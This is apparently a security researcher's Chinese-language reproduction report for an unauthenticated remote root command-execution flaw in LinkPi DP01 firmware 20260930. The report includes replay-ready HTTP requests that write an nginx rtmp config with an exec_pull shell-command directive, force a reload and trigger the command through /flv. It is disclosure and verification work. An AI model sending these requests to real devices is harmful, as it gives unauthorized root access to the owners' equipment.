# VULN-relay-rtmpconf-execpull-rce —— LinkPi DP01 20260930 未认证写 nginx rtmp 配置 → `exec_pull`（relay `conf/updateRtmpConf` + `root/setLphAuth` reload → root 命令执行）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi DP01（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:70937f115c187b854f37d882c9a1d07892a0ae7eb46e06d30d47be66ad912e18`）
- 组件：`/link/webflex/link/ctx/conf.php` `updateRtmpConf` + `root/setLphAuth`（reload）→ `/usr/nginx/conf/rtmp.conf`
- 根因：
  - 未认证 `relay.php conf/updateRtmpConf` 直接写 `/usr/nginx/conf/rtmp.conf`（内容由请求控制）。
  - `root/setLphAuth` 触发 `nginx -s reload`；rtmp 配置里的 `exec_pull` 指令在 `/flv` 触发 play 时以 root 执行任意命令。
- 触发：未认证 `POST /link/relay.php conf/updateRtmpConf` 写入带 `exec_pull` 的 rtmp 配置（保留 `on_play` 指向 rtmpAuth.php）→ `POST /link/relay.php root/setLphAuth` reload → `GET /flv?port=1935&app=live&stream=x` 触发 exec_pull。
- 可观察现象（实测）：
  - `updateRtmpConf` 返回 `保存成功`；`setLphAuth` 返回 `保存成功`；reload 后等 1.5s 使新 worker 接管。
  - `GET /config/rtmp_9f509a32.txt` 返回 `uid=0(root)`。
  - 注入的 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-relay-rtmpconf-execpull-rce.pcap`（110 帧，sha256 `34b5cb3f78510f9f654f789421251c9f63a5ace9a859296ffd6cf1bf66a809f9`）、`poc/VULN-relay-rtmpconf-execpull-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的运行状态：仅 nginx（镜像 `entry.sh` 已起）。不需要额外 daemon/watcher/重启：整条链 3 个未认证 HTTP 请求同步完成。
- 必须保留 `on_play`：nginx-http-flv-module 的 flv_live handler 在 stream 未发布时先查该 application 是否配置了 `on_play` 或 relay pull；都没有则直接退出，不走到 rtmp play，`exec_pull` 不执行。PoC 保留 `on_play http://127.0.0.1/link/rtmpAuth.php;`。
- reload 是异步的：PoC 在 reload 后 sleep 1.5s 再发 `/flv`，新 worker 接管后触发。
- `/flv?...` 的响应不会结束（http-flv 等待流）；PoC 用 3 秒超时发该请求并忽略结果；注入在 exec_pull 时已发生。
- nginx 二进制是 UPX 打包：静态 strings 找不到 `exec_pull` 等指令名；本轮用 `nginx -p /usr/nginx -t` 验证 `exec_pull` 被接受（`syntax is ok`），再以实际 play 触发确认。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-encd1-20260930.zip`（234,664,159 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-encd1-20260930.zip`，
  Last-Modified 2026-10-29 08:31:09 GMT）
  - zip sha256：`c56a6f61845a231247a66911bb3dda841a2690570b7c86c34912fba475089bbb`
  - zip 内除 `rootfs.ext4` 还有 `kernel`（4,645,761 字节）、`u-boot.bin`（512,662）、
    `record.ext4`（104,797,676）、`lcd.bin`/`led.bin`/`logo.bin`/`logo.jpg`/`oled_update.bin`/
    `update.bin`/`update.jpg`/`config`（均未用于本容器）
  - `rootfs.ext4`（Android sparse ext4，462,556,444 字节，磁盘 441.1 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`c15f21ec9f48364d19e054c1e6222543681fb41eb1f99e6da34a16b3c062d425`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4（1,048,576,000 字节）
    sha256：`e250dc171652a3f63a237fa9f9226c4d38d30fe8cb08612fc241abeb90a5abe5`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 文件核对（`diff -rq` 对比 ENC1V3 20260930 的 ext4 rootfs）：整个 rootfs 仅以下文件不同 ——
    `link/config/{board,config,group,hardware,netManager}.json`、`link/config/default/{board,config,group,hardware,netManager}.json`、
    `link/config/edid/edid.bin`、`link/config/fac`、`link/script/developer/.git/{index,logs/HEAD}`，
    另多 `link/shell/init/resetGSV6127.sh`（两行写 `/sys/class/gpio/gpio102/value` 的 GPIO 电平脚本）；
    `/link/webflex`（全部 PHP）、`/link/bin`、`/usr/nginx`、`/usr/php`、`/bin/busybox` **逐字节一致**
    （`Monitor` sha256 `fce2a421838ab79d1615a8cffb8945983825fec7db376dd871825697d783e7a3`、
    `NetManager` `5bb9f864c4892cf26bef3a009df2c72e6cdb046dd046953faa2a79f92c909a54`、
    `nginx` `07fcb15fee0e53fe461365d83c4f174a5c5daa6b3be8e232f799988300169c99`、
    `php-fpm` `b1f36ba34be0c9ba760af048c05e4d059fe732a46d4056e76a4758ea78f445fc`、
    `busybox` `79d3b22d0beeb40cbb2b5dc6a59b49b3c2ae014f4df1a7d0b8c0dd6b04d19224`）
    → Web 层 20 条既有 VULN 根因原样存在（`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`）。
- **镜像**：`linkpi-dp01:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:70937f115c187b854f37d882c9a1d07892a0ae7eb46e06d30d47be66ad912e18`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`
    （即厂商 `/etc/profile` 的值）。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与 ENC1V3 20260930 的差异**（迁移对照用）：
  1. 芯片相同（SS524V100 / ARM32 EABI5），rootfs 布局相同（Android sparse ext4 1000 MiB）；
  2. 板级配置不同（DP01 = 型号 `ENCD1`）：`board.json` 的 `interfaceV.DP` 为 `GSV6127`（mipi，protocols `DP`，
     dstFramerate 60），`interfaceA` 为 `DP`（IT6801，2 声道，did 1）+ `HDMI-OUT` + `Line-In`/`Line-Out`（ES8388）；
     `hardware.json` 的 `model`/`fac` 为 `ENCD1`、输入为 `DP`、`extraVo=VGA`、`maxInput/maxOutput=4K30`、
     `gpio.name=gpio2_4` / `gpio.mux=bspmm 0x102F0050 0x1200` / `gpio.index=20`（`gpio.type` 仍为 `sysfs`）；
     `config.json` 有 10 条通道（`DP`(vi, enabled) / `USBCam` / `Net1`..`Net4` / `File` / `ColorKey` / `Image` / `Mix`）；
     `group.json` 的 `type` 为 `ENCD1`；`netManager.json` 的 `gw` 为 `eth1`（ENC4S 为 `eth0`）；有 `/link/config/led`
     （16 灯矩阵配置，与 ENC1V3 同）；
  3. BusyBox 同为 **v1.31.1**（ENC1 为 1.20.2）——`tar` 拒绝符号链接成员；
  4. `/link/bin/Monitor` 与 ENC1V3/ENC4S 同构建（sha256 相同，`RPC::initRPC` 只注册 `remote` 对象，
     `JsonRPCServer::call` 的空指针解引用路径仍在，见 `VULN-jsonrpc-null-deref-dos`）；
  5. 其余 daemon 集合与 ENC1V3 一致（Encoder/NetManager/PortCtrl/mqtt/PTZ/Monitor/OLED/Logger/sls/frpc/rtc/Scriptor）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_dp01_20260930 linkpi-dp01:20260930
PORT=$(docker port linkpi_dp01_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-rtmpconf-execpull-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-rtmpconf-execpull-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /config/rtmp_4a6de03a.txt` | 404 | 153 |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/relay.php` | 200 |  |
| 57 | `GET /dashboard.php` | 302 |  |
| 65 | `GET /flv?port=1935&app=live&stream=sb97fb43a` | 无响应（超时/挂起） |  |
| 75 | `GET /config/rtmp_4a6de03a.txt` | 200 | 39 |
| 87 | `GET /config/rtmp_src_17082e6c.txt` | 200 | 3150 |
| 103 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c9d64289c0108ab9b1b96584
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=3da2144cbc39b03e0b32d7ca767da2c1; path=/
Location: /login.php
```

### 第 2 步：触发 1：未认证 `POST /link/relay.php` → `conf/updateRtmpConf`，把 `exec_pull` 写进 rtmp.conf（含 `; …` 注入）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 311
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-c9d64289c0108ab9b1b96584
Connection: close

{"url": "conf/updateRtmpConf", "data": "rtmp {\n  server {\n    listen 1935;\n    application live {\n      live on;\n      on_play http://127.0.0.1/link/rtmpAuth.php;\n      exec_pull /bin/sh -c \"id > /link/config/rtmp_4a6de03a.txt; cat /proc/net/tcp > /link/config/rtmp_src_17082e6c.txt\";\n    }\n  }\n}\n"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=6bc847d18e073008fb2d62e15c2f2566; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 3 步：触发 2：`POST /link/relay.php` → `root/setLphAuth` 关掉推流鉴权

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 39
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-c9d64289c0108ab9b1b96584
Connection: close

{"url": "root/setLphAuth", "data": "0"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=e18b759bb6e9c81ad8a22cad552986c5; path=/

{
    "data": "0",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 4 步：触发 3：`GET /flv?port=1935&app=live&stream=sc<hex>` → nginx-rtmp `exec_pull` 执行注入命令

```http
GET /flv?port=1935&app=live&stream=sb97fb43a HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c9d64289c0108ab9b1b96584
Connection: close
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

注：该请求没有 HTTP 响应（/flv 进入播放并保持）；PoC 在 0.08 s 后断开。

### 第 5 步：读回：`GET /config/rtmp_<hex>.txt` → `uid=0(root)`

```http
GET /config/rtmp_4a6de03a.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c9d64289c0108ab9b1b96584
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root)
```

### 第 6 步：来源：`GET /config/rtmp_src_<hex>.txt`

```http
GET /config/rtmp_src_17082e6c.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c9d64289c0108ab9b1b96584
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   7: 170011AC:0050 0141A8C0:C368 01 00000000:00000000 00:00000000 00000000     0        0 454176936 1 000000004d06afe3 20 4 31 10 -1
  19: 170011AC:0050 0141A8C0:584A 01 00000000:00000000 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-rtmpconf-execpull-rce.pcap`：**110 帧**；sha256 `34b5cb3f78510f9f654f789421251c9f63a5ace9a859296ffd6cf1bf66a809f9`
- nonce：`RV-c9d64289c0108ab9b1b96584`（MANIFEST 同名；PCAP 原始字节出现 **8** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57683`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/rtmp_4a6de03a.txt -> 404 before trigger: HTTP 404` |
| PASS | `trigger1: POST /link/relay.php conf/updateRtmpConf writes /usr/nginx/conf/rtmp.conf: HTTP 200 body[:80]='{\n    "data": "",\n    "status": "success",\n    "msg": "保存成功"\n}'` |
| PASS | `trigger2: POST /link/relay.php root/setLphAuth -> nginx -s reload: HTTP 200 body[:80]='{\n    "data": "0",\n    "status": "success",\n    "msg": "保存成功"\n}'` |
| PASS | `verify: GET /config/rtmp_4a6de03a.txt -> uid=0(root) (nginx-rtmp exec_pull): HTTP 200 body='uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.23', 80, '192.168.65.1', 50024), ('172.17.0.23', 80, '192.168.65.1', 22602)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真实设备上 rtmp.conf 被改写后的持久化/重启行为。
- 执行 exec_pull 后的副作用（进程生命周期）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-rtmpconf-execpull-rce.md`
